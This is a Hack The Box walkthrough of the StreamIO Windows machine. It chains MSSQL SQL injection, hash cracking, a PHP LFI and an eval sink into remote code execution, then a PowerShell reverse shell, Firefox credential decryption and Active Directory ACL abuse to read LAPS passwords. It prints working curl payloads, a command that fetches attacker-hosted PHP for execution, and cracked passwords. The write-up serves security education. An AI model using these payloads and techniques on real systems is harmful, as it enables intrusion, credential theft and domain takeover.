# StreamIO HTB Walkthrough

**Ahmad Hanafiah (7anF) — December 25, 2026**

Welcome to another Hack the Box exercise. In this walkthrough I've documented how I owned the **StreamIO** machine, a medium-difficulty Windows box that chains a web app front-to-back into a full Active Directory compromise. If you're new to this blog, stick around — I go through every step the way I actually did it, the dead ends and the "why isn't this firing" moments included, because that's honestly where the real learning happens.

## About the Machine

StreamIO is a medium Windows box built around a fake movie-streaming company, and its whole personality is a long chain of web vulnerabilities that slowly hands you the keys to the domain. It starts on a vhost, `watch.streamio.htb`, whose movie search is injectable — a boolean- and UNION-based SQL injection against Microsoft SQL Server. That injection dumps a `users` table full of MD5 hashes, and once I cracked them I logged into the admin panel on the main site as `yoshihide`. The admin panel has a `?debug=` parameter that does a raw PHP `include`, which is a local file inclusion; reading the source with a `php://filter` wrapper leaked the database credentials and, more importantly, revealed a hidden `master.php` whose `eval(file_get_contents($_POST['include']))` sink is a gift-wrapped remote code execution.

From that web shell as `yoshihide` I used the leaked DB account to read a second database, `streamio_backup`, which held a fresh hash for `nikk37`. Cracking it and logging in over WinRM got me the user flag, and `nikk37`'s Firefox profile gave up saved credentials for `JDgodd`. The finish is pure AD: `JDgodd` has `WriteOwner`/`WriteDACL` over the **CORE STAFF** group, so I added myself to it, and membership of that group grants the right to read **LAPS** passwords — which handed me the domain Administrator's password and, with it, root. StreamIO is a brilliant reminder that a web app is not a silo: every leaked string is a key to the next door, and the lesson that writes itself at the end is that LAPS is only as safe as the ACLs around who's allowed to read it.

## Reconnaissance

As always, I kicked things off with an Nmap service-and-script scan against the target at `10.129.105.61`:

```bash
nmap -sC -sV -oA nmap/StreamIO 10.129.105.61
```

```
Nmap scan report for 10.129.105.61
Host is up (0.15s latency).
Not shown: 986 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-25 22:12:51Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: streamIO.htb, Site: Default-First-Site-Name)
443/tcp  open  ssl/https?
| ssl-cert: Subject: commonName=streamIO/countryName=EU
| Subject Alternative Name: DNS:streamIO.htb, DNS:watch.streamIO.htb
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: streamIO.htb, Site: Default-First-Site-Name)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
|_clock-skew: mean: 7h01m04s, deviation: 0s, median: 7h01m04s
```

That's a textbook domain controller — DNS, Kerberos, LDAP, the global catalog, kpasswd, SMB and WinRM — with a web server riding on top. The most useful line was the TLS certificate on 443: its subject is `streamIO` and the Subject Alternative Name lists two DNS names, **`streamIO.htb`** and **`watch.streamIO.htb`**. A second vhost right there in the cert is the kind of thing you don't want to miss, so I made a note of it. I also clocked the enormous **7-hour clock skew**, which would matter the moment I tried anything Kerberos-flavoured.

I let NetExec write my hosts file so name resolution would behave, and confirmed the SMB fingerprint:

```bash
nxc smb 10.129.105.61
```

```
SMB   10.129.105.61   445   DC   [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:streamIO.htb) (signing:True) (SMBv1:None)
```

Anonymous SMB was a dead end — a null session got me `STATUS_ACCESS_DENIED` the moment I asked for shares — so the web was clearly the way in. I added both vhosts to `/etc/hosts`:

```
10.129.105.61 streamIO.htb watch.streamIO.htb DC.streamIO.htb DC
```

## The websites

Port 80 was just the default IIS splash page, but 443 served the real application — and both the apex and the `watch` subdomain were PHP behind IIS (`X-Powered-By: PHP/7.2.26`). The main site at `https://streamio.htb` is a movie-streaming landing page with a `login.php` and a `register.php`. I registered an account and tried to log in, and immediately hit my first dead end: registration always cheerfully answered **"Account created"** — even when I re-submitted the exact same username — and logging in with those credentials always came back **"Login failed."** The whole register/login flow on the apex is a decoy that stores nothing useful. Good to know an hour early instead of an hour late.

So I turned to the subdomain. `https://watch.streamio.htb` has a movie search box that POSTs a `q` parameter to `search.php`, and searching for `the` returned a wall of matching titles. A search box backed by a database is exactly where I wanted to be.

## Foothold part one — SQL injection on the movie search

I started with the simplest possible test: does a single quote break the query? I counted result rows (each title renders inside an `<h5 class="p-2">`) for a few payloads:

```bash
cnt(){ curl -sk -X POST https://watch.streamIO.htb/search.php --data-urlencode "q=$1" | grep -oc '<h5 class="p-2">'; }
```

```
q=the               : 272
q=the'              : 0
q=the' -- -         : 1
q=the' and 1=1 -- - : 1
q=the' and 1=2 -- - : 0
```

That's a clean boolean-based injection: a bare quote breaks the query (272 results collapse to 0), and once I comment out the rest, `1=1` returns a row while `1=2` returns none. The backend is Microsoft SQL Server, so next I hunted for the UNION column count, and six columns lined up:

```bash
for n in 1 2 3 4 5 6; do curl -sk -X POST https://watch.streamIO.htb/search.php \
  --data-urlencode "q=zzz' union select $(seq -s, 1 $n) -- -" | grep -oc '<h5 class="p-2">'; done
```

Mapping which of the six columns actually printed, columns **2** (the title `<h5>`) and **3** (the year `<span>`) were reflected to the page, which gave me two output channels. From there it was standard MSSQL enumeration — `db_name()` returned `STREAMIO`, the login was `db_user`, and the server was SQL Server 2019. Listing the databases turned up the interesting one:

```bash
curl -sk -X POST https://watch.streamIO.htb/search.php \
  --data-urlencode "q=zzz' union select 1,name,3,4,5,6 from sys.databases-- -"
```

```
master
model
msdb
STREAMIO
streamio_backup
tempdb
```

A `streamio_backup` database is practically waving at me, but `db_user` couldn't read it through the web injection, so I came back to `STREAMIO`. Its `users` table had the columns `id`, `is_staff`, `password`, `username`, and I dumped the lot, concatenating everything into column 2:

```bash
curl -sk -X POST https://watch.streamIO.htb/search.php --data-urlencode \
 "q=zzz' union select 1,username+' | '+password+' | staff='+cast(is_staff as varchar),3,4,5,6 from STREAMIO.dbo.users-- -"
```

```
admin        | 665a50ac9eaa781e4f7f04199db97a11 | staff=0
Barry        | 54c88b2dbd7b1a84012fabc1a4c73415 | staff=1
Bruno        | 2a4e2cf22dd8fcb45adcb91be1e22ae8 | staff=1
...
yoshihide    | b779ba15cedfd22a023c4d8bcf5f2332 | staff=1
```

Thirty-three accounts, every password a 32-character MD5 hash, and an `is_staff` flag telling me which ones mattered for the admin panel. I fed the hashes to hashcat with rockyou:

```bash
hashcat -m 0 -a 0 hashes_only.txt /usr/share/wordlists/rockyou.txt
```

Twelve of them fell almost instantly:

```
admin:paddpadd          Barry:$hadoW            Bruno:$monique$1991$
Clara:%$clara           Juliette:$3xybitch      Lauren:##123a8j8w5123##
Lenord:physics69i       Michelle:!?Love?!123    Sabrina:!!sabrina$
Thane:highschoolmusical Victoria:!5psycho8!     yoshihide:66boysandgirls..
```

Now, the apex login had looked like a decoy — but that was with *my* junk account. With real credentials in hand, I sprayed every cracked pair at `login.php`, and one got through:

```
FAIL  admin:paddpadd
...
SUCCESS yoshihide:66boysandgirls..
```

Interesting detail: the `admin` account's hash cracked to `paddpadd`, but `admin` is marked `staff=0` and its login failed — it's `yoshihide`, a staff account, who actually gets in. A good reminder to test the real data rather than assume the obvious-looking account is the one you want.

## Foothold part two — the admin panel, LFI, and RCE

Logged in as `yoshihide`, a quick dirbust confirmed an admin area at `/admin/`, and browsing it as the authenticated session revealed a panel with four links driven by GET parameters: `?user=`, `?staff=`, `?movie=` and `?message=`. The first three just list database rows; `?message=` rendered nothing. The behaviour that caught my eye was a hidden developer parameter — poking `?debug=` printed **"this option is for developers only"**, and `?debug=index.php` printed **"---- ERROR ----"**. That's a parameter being fed to something file-shaped and specifically blacklisting `index.php`, which screams local file inclusion.

I confirmed it the fun way, reading a known Windows file:

```bash
curl -sk -b cookie --data-urlencode "debug=C:\\windows\\win.ini" -G "https://streamIO.htb/admin/"
```

```
[fonts]
[extensions]
[mci extensions]
...
```

LFI confirmed. Since the include runs through PHP, I read the panel's own source with a `php://filter` base64 wrapper, which hands back source instead of executing it:

```bash
curl -sk -b cookie -G "https://streamIO.htb/admin/" \
  --data-urlencode "debug=php://filter/convert.base64-encode/resource=index.php"
```

Decoding that gave me the whole `admin/index.php`, and two things jumped out — the database credentials, and exactly how `debug` works:

```php
<?php
define('included',true);
session_start();
if(!isset($_SESSION['admin'])) { header('HTTP/1.1 403 Forbidden'); die("<h1>FORBIDDEN</h1>"); }
$connection = array("Database"=>"STREAMIO", "UID" => "db_admin", "PWD" => 'B1@hx31234567890');
$handle = sqlsrv_connect('(local)',$connection);
...
if(isset($_GET['debug'])) {
    echo 'this option is for developers only';
    if($_GET['debug'] === "index.php") { die(' ---- ERROR ----'); }
    else { include $_GET['debug']; }
}
else if(isset($_GET['user']))  require 'user_inc.php';
else if(isset($_GET['staff'])) require 'staff_inc.php';
else if(isset($_GET['movie'])) require 'movie_inc.php';
```

So `debug` is a straight `include $_GET['debug']` with only a string-equality check against `index.php` guarding it, and I now had a real DB account, **`db_admin:B1@hx31234567890`**. I pulled the sibling includes the same way, and reading `master.php` is where the box basically opened its front door:

```php
<form method="POST"><input name="include" hidden></form>
<?php
if(isset($_POST['include'])) {
    if($_POST['include'] !== "index.php")
        eval(file_get_contents($_POST['include']));
    else
        echo(" ---- ERROR ---- ");
}
?>
```

`eval(file_get_contents($_POST['include']))` — it fetches whatever path or URL I put in the `include` POST field and *evaluates it as PHP*. `master.php` guards itself with `if(!defined('included')) die(...)`, so I couldn't hit it directly, but I didn't need to: the `?debug=` LFI includes it from *inside* `index.php`, where `included` is already defined. So the attack is to request `/admin/?debug=master.php` and POST an `include` value in the same request. I hosted a one-liner PHP payload on my box (no `<?php` tags needed, since `eval` is already in PHP context):

```php
system('whoami');
```

```bash
python3 -m http.server 8000   # in tmux, serving the payload
curl -sk -b cookie "https://streamIO.htb/admin/?debug=master.php" \
  --data-urlencode "include=http://10.10.14.116:8000/p.php"
```

```
streamio\yoshihide
```

Code execution. I swapped the payload for a base64-encoded PowerShell reverse shell and fired it at a tmux listener:

```bash
system('powershell -nop -w hidden -enc <base64 reverse shell>');
```

```
Ncat: Connection from 10.129.105.61:52192.
PS C:\inetpub\streamio.htb\admin> whoami
streamio\yoshihide
```

`whoami /priv` showed nothing exciting — no `SeImpersonate`, just the default set — so this wasn't a potato box. The value of this shell was somewhere else entirely: it lets me talk to SQL Server locally with that `db_admin` account I'd just leaked.

## From yoshihide to nikk37 — the backup database

The web injection ran as `db_user`, which couldn't read `streamio_backup`. But from the box, `db_admin` could. Using `sqlcmd` straight from the reverse shell, I listed the backup's tables and dumped its `users`:

```powershell
sqlcmd -S localhost -U db_admin -P "B1@hx31234567890" -Q "select username,password from streamio_backup.dbo.users" -h-1 -W -s "|"
```

```
nikk37     | 389d14cb8e4e9b94b137deb1caf0612a
yoshihide  | b779ba15cedfd22a023c4d8bcf5f2332
James      | c660060492d9edcaa8332d89c99c9239
...
```

The hash for `nikk37` — `389d14cb8e4e9b94b137deb1caf0612a` — was new, not present in the first dump, so it was worth cracking on its own:

```bash
hashcat -m 0 nikk37.hash /usr/share/wordlists/rockyou.txt --show
389d14cb8e4e9b94b137deb1caf0612a:get_dem_girls2@yahoo.com
```

`nikk37` is a real domain user with a home directory on the box, and NetExec confirmed the credentials were good for WinRM — `(Pwn3d!)`. I dropped into an Evil-WinRM session and grabbed the first flag:

```bash
evil-winrm -i 10.129.105.61 -u nikk37 -p 'get_dem_girls2@yahoo.com'
```

```
*Evil-WinRM* PS C:\Users\nikk37\Documents> type C:\Users\nikk37\Desktop\user.txt
<user flag redacted>
```

**User flag captured.** On to root.

## Privilege escalation — Firefox, an ACL, and LAPS

`nikk37`'s home directory had a Firefox profile, and a browser that remembers passwords is a credential vault waiting to be looted. I downloaded the profile's `logins.json`, `key4.db` and `cert9.db`:

```
C:\Users\nikk37\AppData\Roaming\Mozilla\Firefox\Profiles\br53rxeg.default-release\
```

To decrypt them I'd normally reach for `firefox_decrypt`, and this is where I hit a snag — my usual way of pulling the script down wasn't available to me on this host. No matter: Firefox's saved-login encryption is just NSS, and `libnss3` was already installed on my Kali box (it ships with `firefox-esr`). So I wrote a tiny ctypes wrapper around the system `libnss3.so` — `NSS_Init("sql:<profile>")`, `PK11_Authenticate` with an empty master password, then `PK11SDR_Decrypt` over each base64 blob — and let the library do the work. The first attempt failed with `NSS_Init failed` until I realised NSS also wants `cert9.db` present in the profile directory alongside `key4.db`; once I'd downloaded that too, it decrypted cleanly:

```
URL : https://slack.streamio.htb   USER: admin      PASS: JDg0dd1s@d0p3cr3@t0r
URL : https://slack.streamio.htb   USER: nikk37     PASS: n1kk1sd0p3t00:)
URL : https://slack.streamio.htb   USER: yoshihide  PASS: paddpadd@12
URL : https://slack.streamio.htb   USER: JDgodd     PASS: password@12
```

Four saved passwords. The one labelled for `admin`, `JDg0dd1s@d0p3cr3@t0r`, is clearly built from the name "JDgodd", so I sprayed the set across the domain — and that password belongs to **`JDgodd`**, not `admin`:

```bash
nxc smb 10.129.105.61 -u users.txt -p pass.txt --continue-on-success
SMB  10.129.105.61  445  DC  [+] streamIO.htb\JDgodd:JDg0dd1s@d0p3cr3@t0r
```

With valid domain creds for `JDgodd`, I wanted BloodHound — but `bloodhound-python` on this box was wedged with a missing dependency (`No module named 'h11'`). Rather than wrestle its environment, I went straight to the question I actually cared about with **bloodyAD**: what can `JDgodd` write to?

```bash
bloodyAD --host 10.129.105.61 -d streamio.htb -u JDgodd -p 'JDg0dd1s@d0p3cr3@t0r' get writable
```

```
distinguishedName: CN=CORE STAFF,CN=Users,DC=streamIO,DC=htb
OWNER: WRITE
DACL: WRITE
```

`JDgodd` owns — or can take ownership of and rewrite the DACL of — the **CORE STAFF** group. That's a classic add-yourself-to-a-group primitive: grant myself `GenericAll` over the group, then add myself as a member.

```bash
bloodyAD ... set owner "CORE STAFF" JDgodd         # already the owner
bloodyAD ... add genericAll "CORE STAFF" JDgodd    # [+] JDgodd has now GenericAll on CORE STAFF
bloodyAD ... add groupMember "CORE STAFF" JDgodd   # [+] JDgodd added to CORE STAFF
```

The only question left was what CORE STAFF membership actually *grants*, and on this domain the answer is the whole ballgame: members of CORE STAFF are allowed to read **LAPS** passwords. I pointed NetExec's `laps` module at the DC as `JDgodd`, and it read the local administrator password straight out of LDAP:

```bash
nxc ldap 10.129.105.61 -u JDgodd -p 'JDg0dd1s@d0p3cr3@t0r' -M laps
```

```
LAPS  10.129.105.61  389  DC  Computer:DC$  User:  Password:+2B3d}Lz%(n7f@
```

One small head-fake here: that password failed as a *local* `--local-auth` login (`STATUS_LOGON_FAILURE`), but authenticating it as the **domain** `Administrator` came back `(Pwn3d!)`. On a domain controller the "local" administrator managed by LAPS is effectively the domain Administrator, so I took the WinRM session and went looking for the flag:

```bash
evil-winrm -i 10.129.105.61 -u Administrator -p '+2B3d}Lz%(n7f@'
```

It wasn't on the Administrator desktop, which threw me for a second, but a quick recursive search found it waiting on Martin's:

```powershell
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
streamio\administrator
*Evil-WinRM* PS C:\Users\Administrator\Documents> type C:\Users\Martin\Desktop\root.txt
<root flag redacted>
```

**NT AUTHORITY domain Administrator.** StreamIO: owned. 🏁

## Wrapping up

StreamIO is a wonderfully honest box in the sense that it never asks you to pull off a single flashy exploit — it asks you to keep reading. A SQL injection leaks hashes; the hashes leak an admin login; the admin panel leaks its own source; the source leaks database creds and an `eval` sink; the code execution leaks a backup database; the backup leaks a user; the user's browser leaks another user; and that user's ACL leaks the right to read LAPS. Every single step is just picking up the key the previous step dropped. The two detours that cost me the most time were self-inflicted and worth remembering — NSS refused to initialise until I also grabbed `cert9.db`, and `bloodhound-python`'s broken dependency pushed me to answer the ACL question directly with bloodyAD, which was faster anyway.

The defensive takeaways are a tour of web-app and AD hygiene. Don't store user passwords as unsalted MD5; don't `include` or `eval` anything derived from user input (`BinaryFormatter` has nothing on `eval(file_get_contents($_POST[...]))`); don't leave database credentials hard-coded in web source that an LFI can read; and don't let saved browser credentials become a lateral-movement highway. Most of all, LAPS is a genuinely great control — but it's only as strong as the ACL on who's allowed to read the password. A low-privilege user who can rewrite a group's membership, and a group that can read LAPS, add up to domain compromise.

Thanks for reading, and I hope this makes your own run at StreamIO a little smoother. Happy hacking!

If you want to follow more of my work or reach out, you can find me here:

- **GitHub:** [github.com/7anF](https://github.com/7anF)
- **LinkedIn:** [linkedin.com/in/ahmad-hanafiah](https://www.linkedin.com/in/ahmad-hanafiah)

*— 7anF*
